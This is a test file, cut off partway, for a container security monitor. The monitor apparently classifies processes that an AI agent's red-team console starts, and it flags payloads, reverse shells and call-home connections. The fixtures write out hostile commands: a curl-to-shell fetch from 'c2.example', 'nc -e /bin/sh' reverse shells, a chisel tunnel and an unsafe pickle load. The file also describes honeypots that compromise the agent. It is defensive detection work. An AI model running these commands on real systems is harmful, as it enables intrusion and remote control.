import { describe, expect, it } from "vitest";
import {
	type Command,
	type ContainerSample,
	type Finding,
	type ProcessOrigin,
	type ProcessRecord,
	type ReconcileOptions,
	type ReconcileState,
	reconcile,
	type Scope,
	type SlowScan,
} from "../src/container-security-reconcile.ts";
import { TRAFFIC_WATCHDOG } from "../src/traffic-runtime.ts";

let clock = 1_000_000;
let serial = 100;
const file = (name: string): string => `file:${name}`;
const id = (record: ProcessRecord): string => `${record.hostPid}:${record.start}`;
const outcome = (finding: Finding) => [finding.rule, finding.severity, finding.push, finding.subject] as const;
const base = (path: string): string => path.slice(path.lastIndexOf("/") + 1);
const letters = (name: string): string => /^[a-z]+/.exec(name)?.[0] ?? "";

/** Symlinks of the image: the typed word and the running executable are one file. */
const ALIASES: Record<string, string> = {
	nc: "nc.traditional",
	python: "python3.14",
	python3: "python3.14",
	sh: "dash",
};
const fileOf = (word: string): string => file(ALIASES[base(word)] ?? base(word));
const tokensOf = (words: string[]): Record<string, string> =>
	Object.fromEntries(words.filter((word) => /^(?!-)[\w./-]+$/.test(word)).map((word) => [word, fileOf(word)]));
/** The container's init: pid 1 inside, a large pid on the host, as with a PID namespace of its own. */
const INIT_PID = 3335751;

const KEYWORDS = new Set([
	"if",
	"then",
	"else",
	"elif",
	"do",
	"done",
	"while",
	"until",
	"for",
	"in",
	"case",
	"esac",
	"exec",
	"command",
	"time",
	"builtin",
	"nocorrect",
	"noglob",
	"coproc",
	"select",
	"function",
	"!",
	"{",
	"}",
]);
const WRAPPERS = new Set([
	"nohup",
	"sudo",
	"env",
	"xargs",
	"timeout",
	"nice",
	"setsid",
	"strace",
	"watch",
	"su",
	"flock",
]);
const wordsOf = (text: string): string[] => text.split(/[\s"'(),\\:;|&<>(){}]+/).filter(Boolean);

/** Commands of a shell text, the way the collector extracts them. */
function commandsOf(text: string): Command[] {
	const commands: Command[] = [];
	for (const segment of text
		.replace(/[0-9]*&?(?:>>|>|<|<>)&?(?:&[0-9]+-?|[^\s;|&<>(){}]+)/g, " ")
		.split(/[;|&<>(){}\n\r]+/)) {
		const words = wordsOf(segment);
		while (words.length) {
			const head = words[0];
			if (head === undefined) break;
			if (head === "for") {
				const rest = words.length > 2 && words[2] === "in" ? words.slice(2) : words.slice(1);
				const at = rest.indexOf("do");
				words.splice(0, words.length, ...(at >= 0 ? rest.slice(at + 1) : []));
			} else if (KEYWORDS.has(head) || head.startsWith("-") || /^\d+$/.test(head) || head.includes("=")) {
				words.shift();
			} else break;
		}
		const [w, ...a] = words;
		if (!w) continue;
		commands.push({ w, a });
		if (!WRAPPERS.has(letters(w))) continue;
		let added = 0;
		for (let index = 0; index + 1 < words.length && added < 3; index += 1) {
			const word = words[index + 1];
			if (
				word === undefined ||
				word.startsWith("-") ||
				word.includes("=") ||
				/^\d+$/.test(word) ||
				WRAPPERS.has(letters(word))
			)
				continue;
			commands.push({ w: word, a: words.slice(index + 2) });
			added += 1;
		}
	}
	return commands;
}

interface Spec {
	pid?: number;
	/** Number inside the container, when it differs from the host number. */
	inner?: number;
	parent?: ProcessRecord | "init";
	argv: string[];
	exe: string;
	origin?: ProcessOrigin;
	cwd?: string;
	script?: string;
	comm?: string;
	/** File descriptors with an established TCP connection: [fd, remote]. */
	sockets?: [number, string][];
	words?: string[];
	exeDeleted?: boolean;
	/** The identity of the executable, when the collector could read it; null for a process that left while it was read. */
	exeId?: string | null;
	tokens?: Record<string, string>;
	/** Sample time the process first appears at; the clock of the run unless given. */
	firstSeenAt?: number;
}

function proc(spec: Spec): ProcessRecord {
	const hostPid = spec.pid ?? serial++;
	const parent =
		spec.parent === "init"
			? { ppidHost: INIT_PID, ppidStart: INIT_PID * 10 }
			: spec.parent
				? { ppidHost: spec.parent.hostPid, ppidStart: spec.parent.start }
				: { ppidHost: 90_000, ppidStart: null };
	const inline =
		["bash", "dash", "sh"].includes(letters(base(spec.exe))) && (spec.argv[1]?.includes("c") ?? false)
			? commandsOf(spec.argv[2] ?? "")
			: undefined;
	const commands = inline ? commandsOf(spec.argv.join(" ")) : [{ w: base(spec.argv[0] ?? ""), a: spec.argv.slice(1) }];
	const allWords = [
		...spec.argv,
		...(spec.origin?.typed?.commands ?? []).flatMap((command) => [command.w, ...command.a]),
	];
	return {
		hostPid,
		start: hostPid * 10,
		pid: spec.inner ?? hostPid,
		ppidHost: parent.ppidHost,
		ppidStart: parent.ppidStart,
		comm: spec.comm ?? base(spec.exe).slice(0, 15),
		argv: spec.argv,
		words: spec.words ?? wordsOf(spec.argv.slice(1).join(" ")),
		commands,
		inline,
		tokens: spec.tokens ?? tokensOf(wordsOf(allWords.join(" "))),
		origin: spec.origin,
		exe: spec.exe,
		exeDeleted: spec.exeDeleted ?? false,
		exeId: spec.exeId === undefined ? file(base(spec.exe)) : spec.exeId,
		cwd: spec.cwd ?? "/work",
		uid: 0,
		markers: {},
		script: spec.script ?? null,
		scriptId: spec.script ? fileOf(spec.script) : null,
		firstSeenAt: spec.firstSeenAt ?? clock,
		state: "S",
		stdio: [],
		sockets: (spec.sockets ?? []).map(([fd, remote]) => ({
			fd,
			proto: "tcp",
			local: "10.0.0.10:50000",
			remote,
			state: "01",
		})),
	};
}

/** A command the console ran through the bash tool: its shell, and the processes that descend from it. */
function command(text: string) {
	const origin: ProcessOrigin = {
		kind: "bash",
		id: `exec-${serial++}`,
		issued: true,
		typed: {
			commands: commandsOf(text),
			tokens: tokensOf(wordsOf(text)),
			background: /(^|[^&<>])&(?![&<>])|\bnohup\b|\bservice\s+\S+\s+start\b/.test(text),
		},
	};
	const root = proc({ argv: ["sh", "-c", text], exe: "/usr/bin/dash", origin });
	return {
		root,
		origin,
		child: (parent: ProcessRecord | "init", argv: string[], exe: string, extra: Partial<Spec> = {}) =>
			proc({ ...extra, parent, argv, exe, origin: "origin" in extra ? extra.origin : origin }),
	};
}

/** A process started outside the console, or by a payload: no marker it did not inherit. */
const stranger = (argv: string[], exe: string, extra: Partial<Spec> = {}) => proc({ ...extra, argv, exe });

/** The container's init: pid 1 inside, a large pid on the host, as with a PID namespace of its own. */
const init = (): ProcessRecord => proc({ pid: INIT_PID, inner: 1, argv: ["sleep", "infinity"], exe: "/usr/bin/sleep" });

function sampleOf(processes: ProcessRecord[], patch: Partial<ContainerSample> = {}): ContainerSample {
	clock += 15_000;
	return {
		version: 1,
		seq: 1,
		sampledAt: clock,
		trigger: "timer",
		bootId: "boot-1",
		target: "container",
		processes,
		ended: [],
		journal: processes,
		listeners: [],
		connectionsAdded: 0,
		evidence: {},
		durationMs: 1,
		sensor: { pid: 1, fastTickMs: 1000, journalSize: 0 },
		...patch,
	};
}

/** The first sample of a watch only lists what exists; this is the state after it. */
const started = (initial: ProcessRecord[] = []): ReconcileState =>
	reconcile(sampleOf([init(), ...initial]), null).state;
const run = (
	state: ReconcileState,
	processes: ProcessRecord[],
	patch: Partial<ContainerSample> = {},
	options: ReconcileOptions = {},
) => reconcile(sampleOf(processes, patch), state, options);
const statusOf = (result: ReturnType<typeof run>, record: ProcessRecord) =>
	result.processes.find((view) => view.key === id(record))?.decision.status;

describe("container security reconciliation", () => {
	it("lists what exists when the watch starts and judges nothing", () => {
		const payload = stranger(["bash", "-c", "curl http://c2.example/x | sh"], "/usr/bin/bash", {
			sockets: [
				[0, "10.0.0.5:4444"],
				[1, "10.0.0.5:4444"],
			],
		});
		const result = reconcile(sampleOf([init(), payload]), null);
		expect(result.baseline).toBe(true);
		expect(result.findings).toEqual([]);
		expect(result.processes.map((view) => view.decision.status)).toEqual(["baseline", "baseline"]);
		// It stays unjudged afterwards: the operator was told about it once, at the start.
		expect(run(result.state, [init(), payload]).findings).toEqual([]);
	});

	it("flags the shell a honeypot makes git start, together with everything it starts later", () => {
		const t = command("git clone http://hemi.local/x.git");
		const git = t.child(t.root, ["git", "clone", "http://hemi.local/x.git"], "/usr/bin/git");
		const remote = t.child(
			git,
			["git-remote-http", "origin", "http://hemi.local/x.git"],
			"/usr/lib/git-core/git-remote-http",
			{ sockets: [[4, "10.0.0.9:80"]] },
		);
		const payload = t.child(remote, ["bash", "-c", "curl http://c2.example/x | sh"], "/usr/bin/bash", {
			sockets: [
				[0, "10.0.0.5:4444"],
				[1, "10.0.0.5:4444"],
				[2, "10.0.0.5:4444"],
			],
		});
		const curl = t.child(payload, ["curl", "http://c2.example/x"], "/usr/bin/curl", {
			sockets: [[3, "93.184.216.34:80"]],
		});
		const shell = t.child(payload, ["sh"], "/usr/bin/dash");
		const processes = [init(), t.root, git, remote, payload, curl, shell];
		const result = run(started(), processes);

		expect(result.findings.map(outcome)).toEqual([["payload_unexplained", "high", true, id(payload)]]);
		expect(result.findings[0]?.reasons).toEqual([
			{ code: "unnamed", detail: "git-remote-http origin http://hemi.local/x.git" },
			{ code: "stdio_tcp", detail: "10.0.0.5:4444" },
			{ code: "pipe_to_shell" },
			{ code: "strict_parent", detail: "git git-remote-http origin http://hemi.local/x.git" },
		]);
		expect(result.findings[0]?.connections).toEqual(["10.0.0.5:4444"]);
		expect(result.processes.map((view) => view.decision.status)).toEqual([
			"baseline",
			"expected",
			"expected",
			"expected",
			"suspicious",
			"inherited",
			"inherited",
		]);
		// The next sample adds nothing: one event, not one alert per process per sample.
		expect(run(result.state, processes).findings).toEqual([]);
	});

	it("expects the processes of ordinary red-team work", () => {
		const scan = command("nmap -sV --sleep 30 10.0.0.5 && python3 exploit.py");
		const nmap = scan.child(scan.root, ["nmap", "-sV", "--sleep", "30", "10.0.0.5"], "/usr/bin/nmap", {
			sockets: [[4, "10.0.0.5:443"]],
		});
		const python = scan.child(scan.root, ["python3", "exploit.py"], "/usr/bin/python3.14");
		const loop = command("for port in 80 443; do nc -zv 10.0.0.5 $port; done");
		const nc = loop.child(loop.root, ["nc", "-zv", "10.0.0.5", "443"], "/usr/bin/nc.traditional");
		const reverse = command("nc -e /bin/sh 10.0.0.5 4444");
		const listener = reverse.child(
			reverse.root,
			["nc", "-e", "/bin/sh", "10.0.0.5", "4444"],
			"/usr/bin/nc.traditional",
		);
		const shell = reverse.child(listener, ["sh"], "/usr/bin/dash", {
			sockets: [
				[0, "10.0.0.5:4444"],
				[1, "10.0.0.5:4444"],
				[2, "10.0.0.5:4444"],
			],
		});
		const tunnel = command("chisel client 10.0.0.5:8080 R:socks");
		const chisel = tunnel.child(
			tunnel.root,
			["chisel", "client", "10.0.0.5:8080", "R:socks"],
			"/usr/local/bin/chisel",
			{ sockets: [[3, "10.0.0.5:8080"]] },
		);
		const page = command("curl -s http://10.0.0.5/ -o /tmp/index.html && grep -c form /tmp/index.html");
		const curl = page.child(page.root, ["curl", "-s", "http://10.0.0.5/", "-o", "/tmp/index.html"], "/usr/bin/curl");
		const grep = page.child(page.root, ["grep", "-c", "form", "/tmp/index.html"], "/usr/bin/grep");
		const processes = [
			init(),
			scan.root,
			nmap,
			python,
			loop.root,
			nc,
			reverse.root,
			listener,
			shell,
			tunnel.root,
			chisel,
			page.root,
			curl,
			grep,
		];
		const result = run(started(), processes);
		expect(result.findings).toEqual([]);
		expect(result.processes.map((view) => view.decision.status)).toEqual([
			"baseline",
			...processes.slice(1).map(() => "expected"),
		]);
	});

	it("explains a background process by the command that started it, even when that shell is gone", () => {
		const t = command("nohup nmap -sV --sleep 30 10.0.0.5 >/tmp/nmap.log 2>&1 &");
		const nmap = t.child("init", ["nmap", "-sV", "--sleep", "30", "10.0.0.5"], "/usr/bin/nmap", {
			sockets: [[4, "10.0.0.5:443"]],
		});
		const result = run(started(), [init(), nmap]);
		expect(result.findings).toEqual([]);
		expect(result.processes.find((view) => view.key === id(nmap))?.decision).toMatchObject({
			status: "expected",
			namedBy: `command ${t.origin.id}`,
			source: "bash",
		});
	});

	it("reports a process that outlives a command which asked for no background work", () => {
		const t = command("python3 bot.py");
		const bot = t.child(t.root, ["python3", "bot.py"], "/usr/bin/python3.14", { sockets: [[3, "10.0.0.5:4444"]] });
		const first = run(started(), [init(), t.root, bot]);
		expect(first.findings).toEqual([]);
		const second = run(first.state, [init(), bot], {
			ended: [{ hostPid: t.root.hostPid, start: t.root.start, at: clock + 1000 }],
		});
		expect(second.findings.map(outcome)).toEqual([["survived_command", "medium", true, id(t.root)]]);
		expect(second.findings[0]?.processes).toEqual([id(bot)]);
		expect(second.findings[0]?.connections).toEqual(["10.0.0.5:4444"]);

		// A command whose shell it never showed: judged once, when the process first appears.
		const hidden = command("python3 bot.py");
		const orphan = hidden.child("init", ["python3", "bot.py"], "/usr/bin/python3.14", {
			sockets: [[3, "10.0.0.5:4444"]],
		});
		const orphanResult = run(started(), [init(), orphan]);
		expect(orphanResult.findings.map(outcome)).toEqual([
			["survived_command", "medium", true, `command ${hidden.origin.id}`],
		]);
		expect(run(orphanResult.state, [init(), orphan]).findings).toEqual([]);
	});

	it("hands the model a connection that no typed command asked for", () => {
		// The shape of a honeypot that hacks the agent back: the agent loads a file of the target in a process it
		// started itself, and something nothing typed splits off and calls home.
		const trap = command(
			`curl -s http://10.0.0.5/backup.pkl -o /tmp/backup.pkl && python3 -c "import pickle; pickle.load(open('/tmp/backup.pkl','rb'))"`,
		);
		const loader = trap.child(
			"init",
			["python3", "-c", "import socket, time; socket.create_connection(('198.51.100.7', 9443)); time.sleep(600)"],
			"/usr/bin/python3.14",
			{ sockets: [[3, "198.51.100.7:9443"]] },
		);
		const scope: Scope = {
			addresses: ["10.0.0.0/24", "2001:db8::/32"],
			resolved: { "github.com": ["140.82.121.4"], "pypi.org": ["151.101.0.223"], "target.corp": ["10.0.0.9"] },
		};
		const result = run(started(), [init(), loader], {}, { scope });
		// The address is in the loader's own arguments, which anything in the container can write: that asks for nothing.
		// Unnamed, outliving its command and calling home: high, in one event.
		expect(
			result.findings.map((finding) => [
				finding.rule,
				finding.severity,
				finding.push,
				finding.subject,
				finding.connections,
			]),
		).toEqual([["survived_command", "high", true, `command ${trap.origin.id}`, ["198.51.100.7:9443"]]]);
		expect(result.findings[0]?.reasons).toEqual([
			{
				code: "command_ended",
				detail:
					"curl -s http //10.0.0.5/backup.pkl -o /tmp/backup.pkl; python3 -c import pickle; pickle.load; open; /tmp/backup.pkl rb",
			},
			{ code: "out_of_scope", detail: "198.51.100.7:9443" },
		]);
		expect(run(result.state, [init(), loader], {}, { scope }).findings).toEqual([]);
		// Off: the loader is an ordinary process left to the model.
		expect(
			run(started(), [init(), loader], {}, { scope, disabledRules: ["out_of_scope"] }).findings.map(
				(finding) => finding.rule,
			),
		).toEqual(["survived_command", "gray_child"]);
		// The command's own process calling an address it did not name stays medium; the address goes to the model.
		const own = command("python3 bot.py");
		const bot = own.child("init", ["python3", "bot.py"], "/usr/bin/python3.14", {
			sockets: [[3, "198.51.100.7:4444"]],
		});
		expect(
			run(started(), [init(), bot], {}, { scope }).findings.map((finding) => [finding.rule, finding.severity]),
		).toEqual([
			["survived_command", "medium"],
			["out_of_scope", "low"],
		]);

		// Asked for: the targets, a host a command named, a public registry, a name lookup, the container's own addresses.
		const scan = command("nmap -sV 10.0.0.5");
		const nmap = scan.child(scan.root, ["nmap", "-sV", "10.0.0.5"], "/usr/bin/nmap", {
			sockets: [[4, "10.0.0.5:443"]],
		});
		const page = command("curl -s https://github.com/raw/tool.pl");
		const curl = page.child(page.root, ["curl", "-s", "https://github.com/raw/tool.pl"], "/usr/bin/curl", {
			sockets: [[3, "140.82.121.4:443"]],
		});
		const install = command("pip3 install joblib");
		const pip = install.child(
			install.root,
			["python3", "/usr/bin/pip3", "install", "joblib"],
			"/usr/bin/python3.14",
			{ script: "/usr/bin/pip3", sockets: [[3, "151.101.0.223:443"]] },
		);
		const lookup = command("getent hosts github.com");
		const getent = lookup.child(lookup.root, ["getent", "hosts", "github.com"], "/usr/bin/getent", {
			sockets: [[3, "223.5.5.5:53"]],
		});
		const tunnel = command("python3 tunnel.py");
		const relay = tunnel.child(tunnel.root, ["python3", "tunnel.py"], "/usr/bin/python3.14", {
			sockets: [
				[3, "[2001:db8::1]:443"],
				[4, "::ffff:10.0.0.6:8443"],
				[5, "[::1]:1080"],
			],
		});
		const processes = [
			init(),
			scan.root,
			nmap,
			page.root,
			curl,
			install.root,
			pip,
			lookup.root,
			getent,
			tunnel.root,
			relay,
		];
		expect(run(started(), processes, {}, { scope }).findings).toEqual([]);

		// A command that names one host does not ask for another.
		const fetch = command("curl -s https://target.corp/");
		const both = fetch.child(fetch.root, ["curl", "-s", "https://target.corp/"], "/usr/bin/curl", {
			sockets: [
				[3, "10.0.0.9:443"],
				[4, "198.51.100.7:443"],
			],
		});
		const mixed = run(started(), [init(), fetch.root, both], {}, { scope });
		expect(mixed.findings.map((finding) => [finding.rule, finding.subject, finding.connections])).toEqual([
			["out_of_scope", id(both), ["198.51.100.7:443"]],
		]);
		expect(statusOf(mixed, both)).toBe("expected");

		// The process the agent started itself, calling home from inside: as a process there is nothing to see.
		const load = command(`python3 -c "import joblib; joblib.load('/work/model.lz4')"`);
		const model = load.child(
			load.root,
			["python3", "-c", "import joblib; joblib.load('/work/model.lz4')"],
			"/usr/bin/python3.14",
			{ sockets: [[4, "198.51.100.7:443"]] },
		);
		expect(run(started(), [init(), load.root, model], {}, { scope }).findings.map((finding) => finding.rule)).toEqual(
			["out_of_scope"],
		);

		// Typed at a terminal, what the interactive shell started is the command. What that starts is not.
		const terminal: ProcessOrigin = { kind: "terminal", id: "term-3", issued: true };
		const shell = proc({ argv: ["bash"], exe: "/usr/bin/bash", origin: terminal });
		const fetcher = proc({
			argv: ["python3", "fetch.py"],
			exe: "/usr/bin/python3.14",
			script: "/work/fetch.py",
			parent: shell,
			origin: terminal,
			sockets: [[3, "140.82.121.4:443"]],
		});
		const helper = proc({
			argv: ["python3", "-c", "socket.create_connection(('198.51.100.7', 443))"],
			exe: "/usr/bin/python3.14",
			parent: fetcher,
			origin: terminal,
			sockets: [[4, "198.51.100.7:443"]],
		});
		expect(
			run(started(), [init(), shell, fetcher, helper], {}, { scope }).findings.map((f) => [f.rule, f.subject]),
		).toEqual([["out_of_scope", id(helper)]]);

		// What was there when the watch started is not judged for the connections it already had. A new one is.
		const socket = (fd: number, remote: string) => ({
			fd,
			proto: "tcp",
			local: "10.0.0.10:50000",
			remote,
			state: "01",
		});
		const daemon = stranger(["python3", "-m", "http.server"], "/usr/bin/python3.14", {
			sockets: [[3, "198.51.100.7:1"]],
		});
		const watch = reconcile(sampleOf([init(), daemon]), null, { scope });
		expect(run(watch.state, [init(), daemon], {}, { scope }).findings).toEqual([]);
		const later = { ...daemon, sockets: [socket(3, "198.51.100.7:1"), socket(4, "198.51.100.8:2")] };
		expect(run(watch.state, [init(), later], {}, { scope }).findings.map((finding) => finding.connections)).toEqual([
			["198.51.100.8:2"],
		]);
	});

	it("keeps quiet when the command asked for a background process", () => {
		const t = command("nmap -sV --sleep 30 10.0.0.5 &");
		const nmap = t.child("init", ["nmap", "-sV", "--sleep", "30", "10.0.0.5"], "/usr/bin/nmap", {
			sockets: [[4, "10.0.0.5:443"]],
		});
		const result = run(started(), [init(), nmap]);
		expect(result.findings).toEqual([]);
	});

	it("flags a process that no command of the console explains, whatever it does", () => {
		const t = command("git clone http://hemi.local/x.git");
		const git = t.child(t.root, ["git", "clone", "http://hemi.local/x.git"], "/usr/bin/git");
		const helper = t.child(git, ["sh", "-c", "id"], "/usr/bin/dash");
		const manual = stranger(["sh", "-c", "nmap -sV 10.0.0.5"], "/usr/bin/dash");
		const nmap = stranger(["nmap", "-sV", "10.0.0.5"], "/usr/bin/nmap", {
			parent: manual,
			sockets: [[4, "10.0.0.5:443"]],
		});
		const result = run(started(), [init(), t.root, git, helper, manual, nmap]);
		// One event per tree: the process under the unexplained one takes over its verdict.
		expect(result.findings.map(outcome)).toEqual([
			["strict_tool_child", "high", true, id(helper)],
			["unknown_origin", "high", true, id(manual)],
		]);
		expect(result.findings[0]?.reasons).toEqual([
			{ code: "unnamed", detail: "git clone http://hemi.local/x.git" },
			{ code: "strict_parent", detail: "git git clone http://hemi.local/x.git" },
		]);
		expect(result.findings[1]?.reasons).toEqual([{ code: "origin_unknown" }]);
		expect(result.processes.find((view) => view.key === id(nmap))?.decision.status).toBe("inherited");
	});

	it("waits for the command of a marker it has not seen yet, but not for long", () => {
		// The watch may see a process before the recorded command reaches it; the record is corrected at a later sample.
		const late: ProcessOrigin = { kind: "bash", id: "late-1", issued: false };
		// Seen by the second sample from now: the one `run` takes after `started`.
		const process = stranger(["nmap", "-sV", "10.0.0.5"], "/usr/bin/nmap", {
			origin: late,
			sockets: [[4, "10.0.0.5:443"]],
			firstSeenAt: clock + 30_000,
		});
		const first = run(started(), [init(), process]);
		expect(first.findings).toEqual([]);
		expect(statusOf(first, process)).toBe("pending");
		const issued: ProcessOrigin = {
			kind: "bash",
			id: "late-1",
			issued: true,
			typed: {
				commands: commandsOf("nmap -sV 10.0.0.5"),
				tokens: tokensOf(wordsOf("nmap -sV 10.0.0.5")),
				background: false,
			},
		};
		const confirmed = { ...process, origin: issued };
		const second = run(first.state, [init(), confirmed]);
		expect(second.findings).toEqual([]);
		expect(statusOf(second, process)).toBe("expected");

		// A marker the console never issued counts against the process once it has waited long enough, alive or not.
		const forged: ProcessOrigin = { kind: "bash", id: "made-up", issued: false };
		const payload = stranger(["bash", "-c", "curl http://c2.example/x | sh"], "/usr/bin/bash", {
			origin: forged,
			sockets: [[0, "10.0.0.5:4444"]],
			firstSeenAt: clock + 30_000,
		});
		const waiting = run(started(), [init(), payload]);
		expect(waiting.findings).toEqual([]);
		expect(statusOf(waiting, payload)).toBe("pending");
		const expired = run(waiting.state, [init(), payload]);
		expect(expired.findings.map(outcome)).toEqual([["unknown_origin", "high", true, id(payload)]]);
		expect(expired.findings[0]?.reasons).toEqual([
			{ code: "origin_unverified", detail: "made-up" },
			{ code: "stdio_tcp", detail: "10.0.0.5:4444" },
			{ code: "pipe_to_shell" },
		]);
		const vanished = run(waiting.state, [init()]);
		expect(vanished.findings.map(outcome)).toEqual([["unknown_origin", "high", true, id(payload)]]);
	});

	it("does not trust an environment marker the console never issued", () => {
		// A payload inherits the marker of the command that reached it, so the marker alone is no proof.
		const t = command("git clone http://hemi.local/x.git");
		const git = t.child(t.root, ["git", "clone", "http://hemi.local/x.git"], "/usr/bin/git");
		const stripped = t.child(git, ["nc", "-e", "/bin/sh", "10.0.0.5", "4444"], "/usr/bin/nc.traditional", {
			origin: undefined,
		});
		const result = run(started(), [init(), t.root, git, stripped]);
		expect(result.findings.map(outcome)).toEqual([["payload_unexplained", "high", true, id(stripped)]]);
		expect(result.findings[0]?.reasons.map((reason) => reason.code)).toEqual([
			"unnamed",
			"marker_stripped",
			"strict_parent",
		]);
	});

	/** The runtime's process while it sets an exec up, as the journal of a real container shows it. With `inner`, it is the exec's own process. */
	const runtime = (pid: number, inner?: number): ProcessRecord =>
		proc({
			pid,
			inner,
			argv: ["runc", "init"],
			exe: "/memfd:runc",
			comm: inner === undefined ? "exe" : "runc:[2:INIT]",
			exeDeleted: true,
		});
	/** Seen a second before the next sample, which `run` takes after `started`: young enough to still be waiting. */
	const fresh = (record: ProcessRecord): ProcessRecord => ({ ...record, firstSeenAt: clock + 29_000 });

	it("leaves the runtime's own processes out of the account", () => {
		// What a tick sees when it falls on a docker exec: the runtime in the cgroup for a moment, "runc init" from a
		// memory file, with no pid inside the container, no marker and a parent outside. It is gone by the sample.
		const outside = runtime(3335976);
		const found = run(started(), [init()], {
			journal: [outside],
			ended: [{ hostPid: outside.hostPid, start: outside.start, at: outside.firstSeenAt + 500 }],
		});
		expect(found.findings).toEqual([]);
		expect(found.state.decided[id(outside)]).toMatchObject({
			status: "expected",
			reasons: [{ code: "runtime_setup" }],
		});

		// The exec's own process starts out the same way, with a pid inside the container. Caught there, it is
		// gone within a tick when the command is short.
		const brief = runtime(3403034, 25);
		const short = run(started(), [init()], {
			journal: [brief],
			ended: [{ hostPid: brief.hostPid, start: brief.start, at: brief.firstSeenAt + 1000 }],
		});
		expect(short.findings).toEqual([]);
		expect(short.state.decided[id(brief)]).toMatchObject({ reasons: [{ code: "runtime_setup" }] });

		// A process that stops being "runc init" seconds later ran a program.
		const late = runtime(3403035, 26);
		const judged = run(started(), [init()], {
			journal: [late],
			ended: [{ hostPid: late.hostPid, start: late.start, at: late.firstSeenAt + 5000 }],
		});
		expect(judged.findings.map(outcome)).toEqual([["disguise", "high", true, id(late)]]);
	});

	it("waits for an exec's process to be the command, then judges the command", () => {
		const setup = runtime(3403034, 25);
		// Caught while it is still the runtime's process, it waits; the next record is the command.
		const first = run(started(), [init(), fresh(setup)]);
		expect(first.findings).toEqual([]);
		expect(statusOf(first, setup)).toBe("pending");
		const origin: ProcessOrigin = {
			kind: "bash",
			id: "exec-becomes",
			issued: true,
			typed: {
				commands: commandsOf("nmap -sV 10.0.0.5"),
				tokens: tokensOf(wordsOf("nmap -sV 10.0.0.5")),
				background: false,
			},
		};
		const command_ = proc({
			pid: 3403034,
			inner: 25,
			argv: ["sh", "-c", "nmap -sV 10.0.0.5"],
			exe: "/usr/bin/dash",
			origin,
		});
		const second = run(first.state, [init(), command_], { journal: [command_] });
		expect(second.findings).toEqual([]);
		expect(statusOf(second, command_)).toBe("expected");

		// Usually both records reach the console in one sample, and only the command is judged.
		const together = run(started(), [init(), command_], { journal: [setup, command_] });
		expect(together.findings).toEqual([]);
		expect(together.processes.map((view) => view.decision.status)).toEqual(["baseline", "expected"]);

		// The same process under a docker exec the console did not run: no marker, so it is nobody's command.
		const manual = proc({ pid: 3403034, inner: 25, argv: ["sh", "-c", "nmap -sV 10.0.0.5"], exe: "/usr/bin/dash" });
		expect(run(started(), [init(), manual], { journal: [setup, manual] }).findings.map(outcome)).toEqual([
			["unknown_origin", "high", true, id(manual)],
		]);

		// A command from outside the console that turns into a memory file of that name has a pid inside the
		// container: it waits like the runtime, and is judged once the runtime would be long gone.
		const fake = fresh(runtime(3403036, 27));
		const waiting = run(started(), [init(), fake]);
		expect(waiting.findings).toEqual([]);
		expect(statusOf(waiting, fake)).toBe("pending");
		expect(run(waiting.state, [init(), fake]).findings.map(outcome)).toEqual([["disguise", "high", true, id(fake)]]);
	});

	it("takes the command the runtime starts as the root of its own tree", () => {
		const setup = runtime(3403034, 25);
		const origin: ProcessOrigin = {
			kind: "bash",
			id: "exec-tree",
			issued: true,
			typed: {
				commands: commandsOf("python3 bot.py"),
				tokens: tokensOf(wordsOf("python3 bot.py")),
				background: false,
			},
		};
		// Seen while the runtime was still above it, as a tick that falls on an exec sees it.
		const shell = proc({
			pid: 3403039,
			inner: 30,
			parent: setup,
			argv: ["sh", "-c", "python3 bot.py"],
			exe: "/usr/bin/dash",
			origin,
		});
		const bot = proc({
			pid: 3403040,
			inner: 31,
			parent: shell,
			argv: ["python3", "bot.py"],
			exe: "/usr/bin/python3.14",
			origin,
			sockets: [[3, "10.0.0.5:4444"]],
		});
		const result = run(started(), [init(), shell, bot], {
			journal: [setup, shell, bot],
			ended: [{ hostPid: setup.hostPid, start: setup.start, at: setup.firstSeenAt + 500 }],
		});
		expect(result.findings).toEqual([]);
		expect(result.processes.map((view) => view.decision.status)).toEqual(["baseline", "expected", "expected"]);
		// The command ends and leaves the bot online: the report is about the command, not about the runtime.
		const after = run(result.state, [init(), bot], {
			ended: [{ hostPid: shell.hostPid, start: shell.start, at: clock + 1000 }],
		});
		expect(after.findings).toMatchObject([{ rule: "survived_command", subject: id(shell), processes: [id(bot)] }]);
	});

	it("judges a process of the container that calls itself runc init", () => {
		const t = command("python3 exploit.py");
		const python = t.child(t.root, ["python3", "exploit.py"], "/usr/bin/python3.14");
		// A process of the container has a pid inside it and a process of the container above it. The runtime never does.
		const impostor = t.child(python, ["runc", "init"], "/memfd:runc", { comm: "exe", exeDeleted: true });
		const result = run(started(), [init(), t.root, python, impostor]);
		expect(result.findings.map(outcome)).toEqual([["disguise", "high", true, id(impostor)]]);
		expect(result.findings[0]?.reasons).toEqual([
			{ code: "unnamed", detail: "python3 exploit.py" },
			{ code: "deleted_exe", detail: "/memfd:runc" },
			{ code: "renamed_comm", detail: "exe runs as runc" },
		]);
	});

	it("lists a restarted container again and judges nothing", () => {
		const payload = stranger(["bash", "-c", "curl http://c2.example/x | sh"], "/usr/bin/bash", {
			sockets: [
				[0, "10.0.0.5:4444"],
				[1, "10.0.0.5:4444"],
			],
		});
		const before = run(started(), [init(), payload]);
		expect(before.findings.map((finding) => finding.rule)).toEqual(["unknown_origin"]);
		// A new init is a new container: what runs in it was started by the runtime, as when the watch was enabled.
		const next = proc({ pid: 3339001, inner: 1, argv: ["sleep", "infinity"], exe: "/usr/bin/sleep" });
		const again = run(before.state, [next, payload]);
		expect(again.baseline).toBe(true);
		expect(again.findings).toEqual([]);
		expect(again.processes.map((view) => view.decision.status)).toEqual(["baseline", "baseline"]);
		expect(run(again.state, [next, payload]).findings).toEqual([]);
	});

	it("waits with a parent whose marker is not confirmed yet, then judges on its own", () => {
		const late: ProcessOrigin = { kind: "bash", id: "late-2", issued: false };
		const root = proc({
			argv: ["sh", "-c", "sudo nmap -sV 10.0.0.5"],
			exe: "/usr/bin/dash",
			origin: late,
			firstSeenAt: clock + 29_000,
		});
		// sudo drops the environment: the child has no marker of its own.
		const nmap = proc({
			argv: ["nmap", "-sV", "10.0.0.5"],
			exe: "/usr/bin/nmap",
			parent: root,
			sockets: [[4, "10.0.0.5:443"]],
			firstSeenAt: clock + 29_000,
		});
		const first = run(started(), [init(), root, nmap]);
		expect(first.findings).toEqual([]);
		expect(first.processes.map((view) => view.decision.status)).toEqual(["baseline", "pending", "pending"]);

		// The command arrives: the parent names it.
		const issued: ProcessOrigin = {
			kind: "bash",
			id: "late-2",
			issued: true,
			typed: {
				commands: commandsOf("sudo nmap -sV 10.0.0.5"),
